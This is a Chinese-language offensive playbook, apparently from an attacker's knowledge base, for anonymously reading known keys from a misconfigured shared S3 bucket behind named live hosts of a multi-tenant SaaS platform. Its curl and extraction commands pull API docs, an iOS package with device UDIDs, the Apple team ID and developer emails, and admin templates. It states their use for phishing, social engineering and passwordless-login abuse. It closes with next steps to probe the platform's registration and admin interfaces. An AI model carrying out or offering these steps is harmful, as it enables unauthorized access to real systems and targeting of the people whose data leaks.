# 共享静态桶已知 Key 匿名直读：对外对接文档 + iOS ad-hoc 签名包 + 后台导入模板

## 0. 前置与定位

- 目标形态：多租户白标 SaaS（大厅 + siteadmin 后台 + `<siteCode>` 租户号），公共静态资源与后台构建产物混放同一个 S3 兼容共享桶。
- 桶/域来源：
  - 前端 `/cocos/config_data.json`（AES 家族密钥解密）中的 `commonOssBucket` / `commonOssDomain`；
  - 任意静态资源 URL 的主机名首段 `<bucket>.<static-domain>`。
- 本桶形态：`?list-type=2` 与 `GET /` 均 403 AccessDenied（桶策略禁列举），但**对象按 ACL 部分公开，已知 Key 直接 GET 得 200**。
  「不可列举」≠「不可读」。目录遍历失效时，靠 key 名继续推进。
- 别名域：`sweykpro.pubs3static.com` 与 `pubsgppp.c1oudfront.com`（CloudFront → 同一 ap-east-1 桶）。
  两域同对象 md5 一致即证明同桶，可互换使用（一域被限速/封禁时换另一域）。

## 1. 入场三连（先定性质，再谈内容）

```bash
B=https://sweykpro.pubs3static.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'

# 阴性：不可列举
curl -s --noproxy '*' -o /dev/null -w 'list=%{http_code}\n' "$B/?list-type=2"   # 403
curl -s --noproxy '*' -o /dev/null -w 'root=%{http_code}\n' "$B/"              # 403
# 阳性：已知 Key
curl -s --noproxy '*' -A "$UA" -o doc.docx -w '%{http_code} %{size_download}\n' \
  "$B/docs/api/openapi_doc.docx"                                               # 200 22884
# 不存在键：本桶返回 403 AccessDenied（S3 XML），部分桶返回 404 NoSuchKey
curl -s --noproxy '*' "$B/zz-nonexist-9137.txt"                                # 403 AccessDenied
```

判据三连：`list-type=2` 403 → 已知 key 200 → 不存在键返回 S3 XML 错误体（不是 200 HTML）。
三条齐才排除 CDN/SPA 兜底页（兜底页对任意路径都 200 HTML）。
另测 `PUT` 探测写权限，本桶 403 —— 结论口径是「可读已公开对象」，不是「可列举可写」。

## 2. Key 字典（按命中优先级）

```
docs/api/openapi_doc.docx                                  # 平台对外对接文档（最高价值）
siteadmin/apisite/<site><YYYY-MM-DD HH-MM-SS>.zip          # iOS ad-hoc 打包产物（含 ipa + 构建日志）
siteadmin/siteadmin.rar                                    # 后台模板/构建包
siteadmin/apisite/siteadmin.zip                            # siteadmin 站点管理包 → template/*.xlsx
siteadmin/<n>.zip                                          # 发行/图标资源
siteadmin/PlatFormDiagram.zip                              # 架构图
siteadmin/active_config.rar                                # 后台配置（常 403，保留作阴性对照）
authCode/<site>/<rand>.json                                # 站点授权码
```

关键点：**带空格/时间戳的文件名必须 URL 编码**（`%20`），否则 403/404 分不清是策略还是路径错。
key 名来源：前端 bundle 硬编码路径、YApi/Apifox 导出页、同族其他租户公开页、固定业务命名规律。

## 3. 对接文档 → 网关主机 + 鉴权契约（本次核心情报）

docx 就是 zip，解 `word/document.xml` 去标签即可读全文：

```bash
unzip -o doc.docx -d x/docx
python3 -c "import re;d=open('x/docx/word/document.xml').read();print(re.sub(r'<[^>]+>','',d))"
```

落地内容形态：

- 北美 / 亚太两个 OpenAPI 网关真实主机：`<na-gw>.wgopenapi.com` / `<ap-gw>.wgopenapi.com`；
- 注册接口：`POST https://<ap-gw>.wgopenapi.com /home/openapiRegister`；
- 请求头契约：`siteCode: <租户号>`、`apiKey: <key>`、`apiSign`（HMAC-SHA256 签名）；
- 大厅免密跳转：`https://web-<siteCode>.<hall-domain>/?userkey=<key>`。

价值：
1. 直接得到「网关主机 + 接口路径 + 鉴权算法 + 必填头」，免去盲扫网关；
2. `/home/openapiRegister` 若未挂人机校验，即成为脚本注册验证入口；
3. `?userkey=` 免密登录格式 → 拿到 key 即等同任意用户登录，属于后台/大厅权限边界测试的高价值线索。

## 4. iOS ad-hoc 包 → 设备 UDID + 开发者身份

```bash
unzip -o ios.zip -d x/ios            # 内含 test01.ipa / Packaging.log / ExportOptions.plist / DistributionSummary.plist
unzip -o x/ios/test01.ipa -d x/ipa
python3 - <<'PY'
import re,glob
p=glob.glob('x/ipa/Payload/*.app/embedded.mobileprovision')[0]
b=open(p,'rb').read()
for k in (b'ProvisionedDevices',b'TeamIdentifier',b'application-identifier',b'Name'):
    i=b.find(k); print(k, b[i:i+400] if i>=0 else 'NOT FOUND')
print('UDID count:', len(re.findall(rb'[0-9a-f]{40}', b)))
PY
grep -aoE '/Users/[^/ ]+|ApplicationIdentifierPrefix|[A-Za-z0-9._%-]+@[A-Za-z0-9.-]+' x/ios/Packaging.log
```

落地内容形态：`ProvisionedDevices` 20 条 40 位 UDID、`TeamIdentifier`（10 位 Apple 团队 ID）、
`CFBundleIdentifier`、Bundle 名、构建机用户名路径、开发者邮箱。
`ExportOptions.plist` / `DistributionSummary.plist` 补充分发方式（ad-hoc）、证书名与打包时间。

价值：
- UDID 是跨租户真实设备清单 → 设备指纹/风控规则反推、社工；
- 团队 ID + 邮箱 + 构建机路径 → 供应链与人员画像，用于钓鱼/凭据攻击面的排序；
- ad-hoc 分发方式说明存在内测分发链，可能配套未公开的下载/更新接口。

## 5. 后台模板 → 字段字典

```bash
unrar x sa.rar x/rar/
for f in x/rar/*.xlsx; do echo "== $f"; unzip -p "$f" xl/sharedStrings.xml | sed 's/<[^>]*>/ /g'; done
```

落地内容形态：`memberBlackBoxSiteTemplate.xlsx`（*会员账号 / 黑盒状态 / 备注）、
`otherBlackBoxSiteTemplate.xlsx`（*参数类型 / *具体参数值 / 黑盒状态 / 备注）、xlsx `comments` 里的作者名。
带 `*` 的是必填列 —— 等于后台导入表单字段名，直接反推后台模块（黑名单/风控）与参数结构。

## 6. 双域同源校验

```bash
for h in sweykpro.pubs3static.com pubsgppp.c1oudfront.com; do
  printf '%s ' "$h"; curl -s --noproxy '*' "https://$h/docs/api/openapi_doc.docx" | md5sum
done   # 本例两域均为 c13b8e9cd42fb84de36f0cc1ca2d339d
```

md5 与 content-length 完全一致 → 同一桶的两个匿名别名。
用途：换域绕过限速；反证某对象 403 是对象级策略而非域名封锁。

## 7. 失败/坑对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| `?list-type=2` 403 | 桶策略禁列举（本类常态） | 走已知 key 直读，别停手 |
| 已知 key 也 403 | 该对象未开放 | 记 403 换 key，不删条目 |
| 403 body 含 `NoSuchBucket` | 桶名/域映射错 | 换 `s3.<region>.amazonaws.com` 或另一别名域 |
| 随机 key 403 `AccessDenied`（非 `NoSuchKey`） | 桶策略对未命中对象也拒 | 有任一已知 key 200 即可定性 |
| 200 但 body 是 HTML 首页 | CDN/SPA 兜底假阳性 | 用不存在键对照，必须拿到 S3 XML 才算真桶 |
| 带空格文件名 404 | 未 URL 编码 | 用 `%20` |
| 体积/状态码异常 | 走 mitm 代理 | `--noproxy '*'` |
| rar/zip 解不开 | 编码或算法 | unrar / 7z；中文名用 `unzip -O GBK` 或 python zipfile |

## 8. 与同族条目的关系

- 本桶的通用判定方法（禁列举 + 已知 key + 双别名 md5）见
  `whitelabel-saas-commonoss-bucket-knownkey-anon-read-apidoc-o`（task#34/#36，8cc131.com / jxyl2.vip 入口，YApi apidoc 清单）；
- 本条是该技术点在 task#33（v298.com 系列）的独立落地，新增情报面：
  **docx 对接文档（网关主机 + HMAC 契约 + userkey 免密格式）**、
  **iOS ad-hoc ipa（20 个设备 UDID + Apple 团队 ID + 开发者身份）**、
  **后台黑盒导入模板（字段字典）**；同名对象在两域 md5 一致。
- 同族可横向复用：共享桶被全部分站引用，一个入口泄露即覆盖全部租户。

## 9. 后续动作建议

1. 用文档给的网关主机与 `siteCode` 对 `/home/openapiRegister` 做接口防护验证（是否人机/频率/重复注册校验）；
2. 用 `?userkey=` 格式测大厅免密跳转是否可越权；
3. 用模板字段名对 `siteadmin` 导入接口做访问控制与参数面测试。